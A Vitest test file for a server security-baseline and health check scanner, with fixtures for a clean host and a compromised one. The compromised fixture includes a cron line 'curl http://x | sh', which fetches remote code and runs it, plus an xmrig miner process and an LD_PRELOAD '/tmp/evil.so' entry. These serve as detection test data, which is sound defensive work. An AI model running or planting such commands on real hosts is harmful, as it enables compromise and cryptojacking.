import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'

import {
  applySchema,
  checkResults,
  createWorkspace,
  findingInstances,
  listFindings,
  openDatabase,
  opsFacts,
  opsJobs,
  opsObservationBatches,
  opsObservations,
  projectResources,
  readSchemaFile,
  type CheckRuleRow,
  type DatabaseHandle,
  type OpsDatabase,
} from '@ops-agent/core-db'

import {
  CHECK_COMMAND,
  CHECK_TYPES,
  enqueueCheckScan,
  evaluateRule,
  parseCheckOutput,
  resumeQueuedCheckScans,
  runCheckScan,
  runCheckScanJob,
} from '../src/services/ops-checks-scan'
import { getOpsJob, listOpsJobs } from '../src/services/ops-jobs-view'
import { checkCoverageView, findingView } from '../src/services/ops-api-views'
import { createOpsProjectsService } from '../src/services/ops-projects'
import type { RemoteToolExecutor } from '../src/services/remote-executor'

const schemaPath = resolve(process.cwd(), '..', 'contracts', 'schema.sql')
const handles: DatabaseHandle[] = []
const dirs: string[] = []

afterEach(() => {
  for (const handle of handles.splice(0)) handle.sqlite.close()
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true })
})

function setup() {
  const dir = mkdtempSync(join(tmpdir(), 'ops-agent-checks-'))
  dirs.push(dir)
  const handle = openDatabase(join(dir, 'test.db'))
  applySchema(handle.sqlite, readSchemaFile(schemaPath))
  handles.push(handle)
  const db: OpsDatabase = handle.db
  const workspace = createWorkspace(db, { name: '项目', folders: [] })
  db.insert(projectResources)
    .values({
      id: 'pr-1',
      workspaceId: workspace.id,
      resourceType: 'server',
      resourceId: 's1',
      enabled: true,
    })
    .run()
  return { db, workspace }
}

function executor(raw: string): RemoteToolExecutor {
  return {
    backupFor: async () => ({}) as never,
    resolveServer: () => null,
    exec: async () => ({ stdout: raw, stderr: '', code: 0 }),
    run: async () => ({ ok: true, content: '' }),
    close: async () => {},
  }
}

function rule(
  checkType: string,
  params: Record<string, unknown> = {},
  overrides: Partial<CheckRuleRow> = {},
): CheckRuleRow {
  return {
    id: `test:${checkType}`,
    workspaceId: null,
    serverId: null,
    pathGlob: null,
    name: checkType,
    category: 'security_baseline',
    severity: 'warning',
    description: null,
    checkType,
    params,
    remediation: null,
    enabled: true,
    builtin: false,
    heavy: false,
    createdAt: '2026-01-01 00:00:00',
    updatedAt: '2026-01-01 00:00:00',
    ...overrides,
  } as CheckRuleRow
}

const DIRTY = [
  '__OPS_CHECK_ID__',
  '0',
  '6.8.0',
  'PRETTY_NAME="Ubuntu 22.04"',
  '__OPS_CHECK_UPTIME__',
  '100.0',
  '__OPS_CHECK_SSH__',
  '/etc/ssh/sshd_config:PermitRootLogin yes',
  '/etc/ssh/sshd_config:PasswordAuthentication yes',
  '__OPS_CHECK_EMPTY_PW__',
  'root',
  '__OPS_CHECK_PERMS__',
  '666 root root /etc/passwd',
  '640 root shadow /etc/shadow',
  '__OPS_CHECK_SUDOERS__',
  'root ALL=(ALL) NOPASSWD: ALL',
  '__OPS_CHECK_SUDOERS_STATUS__',
  'ok',
  '__OPS_CHECK_AUTHKEYS__',
  '666 root /root/.ssh/authorized_keys',
  '__OPS_CHECK_CRON_PERMS__',
  '666 root /etc/cron.d/job',
  '__OPS_CHECK_WORLD_WRITABLE__',
  '777 /tmp',
  '__OPS_CHECK_SUID__',
  '4755 root /tmp/suid',
  '__OPS_CHECK_PORTS__',
  'tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*',
  '__OPS_CHECK_SYSCTL__',
  'net.ipv4.ip_forward=1',
  '__OPS_CHECK_FIREWALL__',
  'firewalld=inactive',
  'ufw=inactive',
  'iptables=',
  '__OPS_CHECK_SELINUX__',
  'Permissive',
  '__OPS_CHECK_SERVICES__',
  'auditd=inactive',
  '__OPS_CHECK_NTP__',
  'no',
  '__OPS_CHECK_DISK__',
  'Filesystem Type 1024-blocks Used Available Capacity Mounted on',
  '/dev/sda1 ext4 100 95 5 95% /',
  '__OPS_CHECK_INODE__',
  'Filesystem Inodes IUsed IFree IUse% Mounted on',
  '/dev/sda1 100 95 5 95% /',
  '__OPS_CHECK_FAILED__',
  'nginx.service loaded failed failed nginx',
  '__OPS_CHECK_OOM__',
  '[1.0] Out of memory: Killed process 123',
  '__OPS_CHECK_ZOMBIE__',
  '2',
  '__OPS_CHECK_MEM__',
  'mem 1000 900',
  'swap 100 10',
  '__OPS_CHECK_LOAD__',
  '10.0 5.0 1.0 1/1 1',
  '2',
  '__OPS_CHECK_RO__',
  '/data',
  '__OPS_CHECK_TMP_EXEC__',
  '755 root /tmp/x',
  '__OPS_CHECK_TMP_HIDDEN__',
  'root /tmp/.x',
  '__OPS_CHECK_LDPRELOAD__',
  '/tmp/evil.so',
  '__OPS_CHECK_DOCKER__',
  '666 root docker /var/run/docker.sock',
  '__OPS_CHECK_MINER__',
  '123 xmrig xmrig --donate',
  '__OPS_CHECK_MINER_FILES__',
  'drwxr-xr-x 2 root root 0 /tmp/kdevtmpfsi',
  '__OPS_CHECK_CRON_SUSPICIOUS__',
  '*/5 * * * * curl http://x | sh',
  '__OPS_CHECK_ROOT_HISTORY__',
  '-rw------- 1 root root 0 /root/.bash_history',
  '0 /root/.bash_history',
].join('\n')

const CLEAN = [
  '__OPS_CHECK_ID__',
  '0',
  '6.8.0',
  'PRETTY_NAME="Ubuntu 22.04"',
  '__OPS_CHECK_UPTIME__',
  '86400',
  '__OPS_CHECK_SSH__',
  '/etc/ssh/sshd_config:PermitRootLogin no',
  '/etc/ssh/sshd_config:PasswordAuthentication no',
  '__OPS_CHECK_EMPTY_PW__',
  '',
  '__OPS_CHECK_PERMS__',
  '644 root root /etc/passwd',
  '640 root shadow /etc/shadow',
  '__OPS_CHECK_SUDOERS__',
  '',
  '__OPS_CHECK_SUDOERS_STATUS__',
  'ok',
  '__OPS_CHECK_AUTHKEYS__',
  '600 root /root/.ssh/authorized_keys',
  '__OPS_CHECK_CRON_PERMS__',
  '644 root /etc/cron.d/job',
  '__OPS_CHECK_WORLD_WRITABLE__',
  '',
  '__OPS_CHECK_SUID__',
  '',
  '__OPS_CHECK_PORTS__',
  'tcp LISTEN 0 128 127.0.0.1:22 0.0.0.0:*',
  '__OPS_CHECK_SYSCTL__',
  'net.ipv4.ip_forward=0',
  '__OPS_CHECK_FIREWALL__',
  'firewalld=active',
  'ufw=inactive',
  'iptables=-P INPUT ACCEPT',
  '__OPS_CHECK_SELINUX__',
  'Enforcing',
  '__OPS_CHECK_SERVICES__',
  'auditd=active',
  '__OPS_CHECK_NTP__',
  'yes',
  '__OPS_CHECK_DISK__',
  'Filesystem Type 1024-blocks Used Available Capacity Mounted on',
  '/dev/sda1 ext4 100 10 90 10% /',
  '__OPS_CHECK_INODE__',
  'Filesystem Inodes IUsed IFree IUse% Mounted on',
  '/dev/sda1 100 10 90 10% /',
  '__OPS_CHECK_FAILED__',
  '',
  '__OPS_CHECK_OOM__',
  '',
  '__OPS_CHECK_ZOMBIE__',
  '0',
  '__OPS_CHECK_MEM__',
  'mem 1000 100',
  'swap 100 1',
  '__OPS_CHECK_LOAD__',
  '0.1 0.2 0.3 1/100 1',
  '2',
  '__OPS_CHECK_RO__',
  '',
  '__OPS_CHECK_TMP_EXEC__',
  '',
  '__OPS_CHECK_TMP_HIDDEN__',
  '',
  '__OPS_CHECK_LDPRELOAD__',
  '',
  '__OPS_CHECK_DOCKER__',
  '660 root docker /var/run/docker.sock',
  '__OPS_CHECK_MINER__',
  '',
  '__OPS_CHECK_MINER_FILES__',
  '',
  '__OPS_CHECK_CRON_SUSPICIOUS__',
  '',
  '__OPS_CHECK_ROOT_HISTORY__',
  '-rw------- 1 root root 10 /root/.bash_history',
  '10 /root/.bash_history',
].join('\n')

describe('parseCheckOutput', () => {
  it('parses identity, security, resource and inventory sections', () => {
    const ctx = parseCheckOutput(DIRTY)
    expect(ctx).toMatchObject({
      uid: 0,
      kernel: '6.8.0',
      os: 'Ubuntu 22.04',
      uptime_seconds: 100,
      selinux: 'permissive',
      ntp: 'no',
      zombies: 2,
    })
    expect(ctx.ssh.permitrootlogin).toBe('yes')
    expect(ctx.empty_passwords).toEqual(['root'])
    expect(ctx.perms['/etc/passwd']).toMatchObject({ mode: '666' })
    expect(ctx.ports[0]).toMatchObject({ proto: 'tcp', address: '0.0.0.0', port: 22 })
    expect(ctx.disks[0]).toMatchObject({ mount: '/', percent: 95 })
    expect(ctx.inodes[0]).toMatchObject({ mount: '/', percent: 95 })
    expect(ctx.memory).toEqual({ total: 1000, used: 900 })
    expect(ctx.swap).toEqual({ total: 100, used: 10 })
    expect(ctx.load).toEqual([10, 5, 1])
    expect(ctx.cpu_count).toBe(2)
    expect(ctx.failed_services).toEqual(['nginx.service'])
    expect(ctx.firewall.firewalld).toBe('inactive')
    expect(ctx.services.auditd).toBe('inactive')
    expect(ctx.miner_processes[0]).toContain('xmrig')
  })

  it('redacts obvious secrets in raw evidence', () => {
    const ctx = parseCheckOutput(
      '__OPS_CHECK_ID__\n0\n\npassword=supersecret\nauthorization: Bearer abc\n',
    )
    expect(ctx.raw).not.toContain('supersecret')
    expect(ctx.raw).not.toContain('Bearer abc')
  })

  it('识别被行数上限截断的采集段', () => {
    const truncated = CLEAN.replace(
      '__OPS_CHECK_INODE__',
      '__OPS_CHECK_TRUNC_DISK__\n__OPS_CHECK_INODE__',
    )
    expect(parseCheckOutput(truncated).truncated_sections).toEqual(['DISK'])
  })

  it('采集脚本为所有可截断段输出覆盖标记', () => {
    const sections = [
      'SSH',
      'EMPTY_PW',
      'SUDOERS',
      'AUTHKEYS',
      'CRON_PERMS',
      'WORLD_WRITABLE',
      'SUID',
      'PORTS',
      'DISK',
      'INODE',
      'FAILED',
      'RO',
      'TMP_EXEC',
      'TMP_HIDDEN',
      'LDPRELOAD',
      'MINER',
      'CRON_SUSPICIOUS',
    ]
    for (const section of sections) {
      expect(CHECK_COMMAND).toContain(`__OPS_CHECK_TRUNC_${section}__`)
    }
  })
})

describe('evaluateRule', () => {
  const ctx = parseCheckOutput(DIRTY)
  const cases: Array<[string, Record<string, unknown>, string]> = [
    ['ssh_option', { option: 'permitrootlogin', bad: ['yes'] }, 'fail'],
    ['empty_passwords', {}, 'fail'],
    ['file_mode', { paths: { '/etc/passwd': ['644'] } }, 'fail'],
    ['sudoers_nopasswd', {}, 'fail'],
    ['authorized_keys_mode', {}, 'fail'],
    ['cron_mode', {}, 'fail'],
    ['world_writable', {}, 'fail'],
    ['suid_paths', {}, 'fail'],
    ['public_ports', { ports: [22] }, 'fail'],
    ['sysctl', { key: 'net.ipv4.ip_forward', bad: ['1'] }, 'fail'],
    ['firewall_active', {}, 'fail'],
    ['selinux', {}, 'fail'],
    ['service_active', { service: 'auditd' }, 'fail'],
    ['ntp_synced', {}, 'fail'],
    ['docker_socket', {}, 'fail'],
    ['root_history', {}, 'fail'],
    ['ld_preload', {}, 'fail'],
    ['tmp_exec', {}, 'fail'],
    ['tmp_hidden', {}, 'fail'],
    ['disk_usage', { warning: 80, critical: 90 }, 'fail'],
    ['inode_usage', { warning: 80, critical: 90 }, 'fail'],
    ['failed_services', {}, 'fail'],
    ['oom_events', {}, 'fail'],
    ['zombie_processes', { threshold: 1 }, 'fail'],
    ['swap_usage', { threshold: 80 }, 'pass'],
    ['memory_usage', { threshold: 90 }, 'fail'],
    ['load_high', { factor: 2 }, 'fail'],
    ['readonly_mounts', {}, 'fail'],
    ['uptime_low', { seconds: 3600 }, 'fail'],
    ['miner_process', {}, 'fail'],
    ['miner_files', {}, 'fail'],
    ['suspicious_cron', {}, 'fail'],
  ]

  it('covers all 32 check types', () => {
    expect(CHECK_TYPES.size).toBe(32)
    expect(cases).toHaveLength(32)
  })

  for (const [checkType, params, expected] of cases) {
    it(`${checkType} -> ${expected}`, () => {
      const outcomes = evaluateRule(rule(checkType, params), ctx)
      expect(outcomes.some((item) => item.status === expected)).toBe(true)
    })
  }

  it('sudoers 段缺失或读取失败时跳过，不判定为安全', () => {
    const missing = parseCheckOutput('__OPS_CHECK_ID__\n0\n')
    expect(evaluateRule(rule('sudoers_nopasswd', {}), missing)[0]).toMatchObject({
      status: 'skipped',
      summary: 'sudoers 段未采集',
    })
    const unreadable = parseCheckOutput(
      CLEAN.replace('__OPS_CHECK_SUDOERS_STATUS__\nok', '__OPS_CHECK_SUDOERS_STATUS__\nerror'),
    )
    expect(evaluateRule(rule('sudoers_nopasswd', {}), unreadable)[0]).toMatchObject({
      status: 'skipped',
      summary: '无法确认 sudoers 读取状态',
    })
  })

  it('marks unknown check types as error', () => {
    const outcomes = evaluateRule(rule('not_a_check'), ctx)
    expect(outcomes[0]).toMatchObject({ status: 'error' })
    expect(outcomes[0]?.summary).toContain('未知检查类型')
  })

  it('采集段被截断时不能把未出现的项目判为正常', () => {
    const truncated = parseCheckOutput(
      CLEAN.replace('__OPS_CHECK_INODE__', '__OPS_CHECK_TRUNC_DISK__\n__OPS_CHECK_INODE__'),
    )
    const outcomes = evaluateRule(rule('disk_usage', { warning: 80, critical: 90 }), truncated)
    expect(outcomes).toHaveLength(1)
    expect(outcomes[0]).toMatchObject({ status: 'skipped' })
    expect(outcomes[0]?.summary).toContain('截断')
  })
})

describe('runCheckScan', () => {
  it('seeds builtin rules, records results and findings, then resolves them on a clean scan', async () => {
    const { db, workspace } = setup()

    const dirty = await runCheckScan(db, executor(DIRTY), { workspaceId: workspace.id })
    expect(dirty.status).toBe('succeeded')
    expect(dirty.progress).toMatchObject({ planned: 1, succeeded: 1, failed: 0 })
    const results = db.select().from(checkResults).all()
    expect(results.length).toBeGreaterThanOrEqual(40)
    expect(listFindings(db, { host: 's1' }).length).toBeGreaterThan(0)
    expect(results.some((row) => row.status === 'fail')).toBe(true)
    const batches = db.select().from(opsObservationBatches).all()
    expect(batches).toHaveLength(2)
    expect(batches.map((row) => row.mode).sort()).toEqual(['check_scan', 'deploy_collect'])
    expect(batches.every((row) => row.resourceId === 's1' && row.status === 'succeeded')).toBe(true)
    const batchIds = new Set(batches.map((row) => row.id))
    const observations = db.select().from(opsObservations).all()
    expect(observations.length).toBeGreaterThan(0)
    expect(observations.every((row) => batchIds.has(row.batchId))).toBe(true)
    expect(
      db
        .select()
        .from(opsFacts)
        .all()
        .every((row) => batchIds.has(row.batchId)),
    ).toBe(true)

    const clean = await runCheckScan(db, executor(CLEAN), { workspaceId: workspace.id })
    expect(clean.status).toBe('succeeded')
    expect(db.select().from(opsObservationBatches).all()).toHaveLength(4)
    const openAfter = db
      .select()
      .from(findingInstances)
      .all()
      .filter((row) => row.workspaceId === workspace.id && row.status === 'open')
    expect(openAfter).toEqual([])
  })

  it('rejects servers outside the project scope', async () => {
    const { db, workspace } = setup()
    const result = await runCheckScan(db, executor(DIRTY), {
      workspaceId: workspace.id,
      servers: ['s1', 'outsider'],
    })
    expect(result.status).toBe('partial')
    expect(result.progress).toMatchObject({ planned: 1, skipped: 1 })
  })

  it('未采集到磁盘数据时保留已有隐患，恢复采集后才解除', async () => {
    const { db, workspace } = setup()
    await runCheckScan(db, executor(DIRTY), { workspaceId: workspace.id })
    const diskFinding = () =>
      listFindings(db, { host: 's1' }).find((item) =>
        String(item.title ?? '').includes('磁盘使用率'),
      )
    expect(diskFinding()?.status).toBe('open')

    // 第二轮没有磁盘段落：规则跳过，不能把上一轮的隐患当成已恢复。
    const noDisk = CLEAN.split('\n')
      .filter((line) => !line.startsWith('/dev/sda1'))
      .join('\n')
    await runCheckScan(db, executor(noDisk), { workspaceId: workspace.id })
    expect(diskFinding()?.status).toBe('open')

    // 第三轮正常采集到低使用率，才允许解除。
    await runCheckScan(db, executor(CLEAN), { workspaceId: workspace.id })
    expect(diskFinding()?.status).toBe('resolved')
  })

  it('磁盘采集被截断时，未出现在结果中的旧隐患保持未解决', async () => {
    const { db, workspace } = setup()
    const crowded = CLEAN.replace(
      '/dev/sda1 ext4 100 10 90 10% /',
      '/dev/sda1 ext4 100 10 90 10% /\n/dev/sdb1 ext4 100 95 5 95% /data',
    ).replace(
      '/dev/sda1 100 10 90 10% /',
      '/dev/sda1 100 10 90 10% /\n/dev/sdb1 100 95 5 95% /data',
    )
    await runCheckScan(db, executor(crowded), { workspaceId: workspace.id })
    const dataFinding = () =>
      listFindings(db, { host: 's1' }).find(
        (item) =>
          item.ruleId === 'builtin:disk_usage_high' && String(item.title ?? '').includes('/data'),
      )
    expect(dataFinding()?.status).toBe('open')

    // 第二轮只采集到前 50 行：/data 被挤掉，但整段带有截断标记。
    const truncated = CLEAN.replace(
      '__OPS_CHECK_INODE__',
      '__OPS_CHECK_TRUNC_DISK__\n__OPS_CHECK_INODE__',
    )
    const second = await runCheckScan(db, executor(truncated), { workspaceId: workspace.id })
    expect(second.status).toBe('succeeded')
    expect(dataFinding()?.status).toBe('open')
    expect(
      db
        .select()
        .from(checkResults)
        .all()
        .filter((row) => row.ruleId === 'builtin:disk_usage_high')
        .at(-1)?.status,
    ).toBe('skipped')

    // 第三轮完整采集且低使用率，才解除。
    await runCheckScan(db, executor(CLEAN), { workspaceId: workspace.id })
    expect(dataFinding()?.status).toBe('resolved')
  })

  it('records per-rule errors when collection fails', async () => {
    const { db, workspace } = setup()
    const failing: RemoteToolExecutor = {
      ...executor(''),
      exec: async () => ({ stdout: '', stderr: 'permission denied', code: 255 }),
    }
    const result = await runCheckScan(db, failing, { workspaceId: workspace.id })
    expect(result.status).toBe('failed')
    expect(db.select().from(opsObservationBatches).all()[0]).toMatchObject({
      status: 'failed',
      resourceId: 's1',
    })
    const results = db.select().from(checkResults).all()
    expect(results.every((row) => row.status === 'error')).toBe(true)
  })
})

describe('巡检后台任务', () => {
  it('入队立即返回 queued，后台执行后变为终态', async () => {
    const { db, workspace } = setup()
    const job = enqueueCheckScan(db, { workspaceId: workspace.id, servers: ['s1'] })
    expect(job.status).toBe('queued')
    expect(job.progress).toMatchObject({ planned: 1, done: 0 })
    expect(db.select().from(opsJobs).all()[0]?.status).toBe('queued')

    const done = await runCheckScanJob(db, executor(CLEAN), job.id)
    expect(done?.status).toBe('succeeded')
    expect(done?.progress).toMatchObject({ done: 1, succeeded: 1 })
    // 同一任务不会被重复执行。
    const again = await runCheckScanJob(db, executor(CLEAN), job.id)
    expect(again?.status).toBe('succeeded')
    expect(db.select().from(opsObservationBatches).all()).toHaveLength(2)
  })

  it('进程重启后把遗留的 running 任务退回队列并继续执行', async () => {
    const { db, workspace } = setup()
    const job = enqueueCheckScan(db, { workspaceId: workspace.id, servers: ['s1'] })
    db.update(opsJobs).set({ status: 'running', startedAt: '2026-11-19 00:00:00' }).run()
    const resumed = resumeQueuedCheckScans(db, executor(CLEAN))
    expect(resumed).toBe(1)
    await new Promise((resolve) => setTimeout(resolve, 200))
    expect(getOpsJob(db, job.id)?.status).toBe('succeeded')
  })

  it('任务列表接口能按工作区与类型查询', () => {
    const { db, workspace } = setup()
    const job = enqueueCheckScan(db, { workspaceId: workspace.id, servers: ['s1'] })
    const rows = listOpsJobs(db, { workspace_id: workspace.id, job_type: 'check_scan' })
    expect(rows.map((row) => row.id)).toContain(job.id)
    expect(getOpsJob(db, job.id)?.job_type).toBe('check_scan')
  })
})

describe('巡检接口视图', () => {
  it('“待处理”筛选包含 open 状态，视图字段为下划线命名', async () => {
    const { db, workspace } = setup()
    await runCheckScan(db, executor(DIRTY), { workspaceId: workspace.id })
    const findings = createOpsProjectsService(db).findings(workspace.id, { status: 'active' })
    expect(findings.length).toBeGreaterThan(0)
    const view = findingView(findings[0]!)
    expect(view).toMatchObject({
      workspace_id: workspace.id,
      server_id: 's1',
      status: 'open',
    })
    expect(view.category_title).toBeTruthy()
    expect(view.last_seen_at).toBeTruthy()

    const coverage = checkCoverageView(
      createOpsProjectsService(db).checkCoverage(workspace.id),
      findings,
    )
    expect(coverage.workspace_id).toBe(workspace.id)
    expect(coverage.last_checked_at).toBeTruthy()
    expect(coverage.summary.findings).toMatchObject({
      open: findings.length,
      active: findings.length,
    })
    expect(coverage.rules[0]).toHaveProperty('rule_id')
  })
})
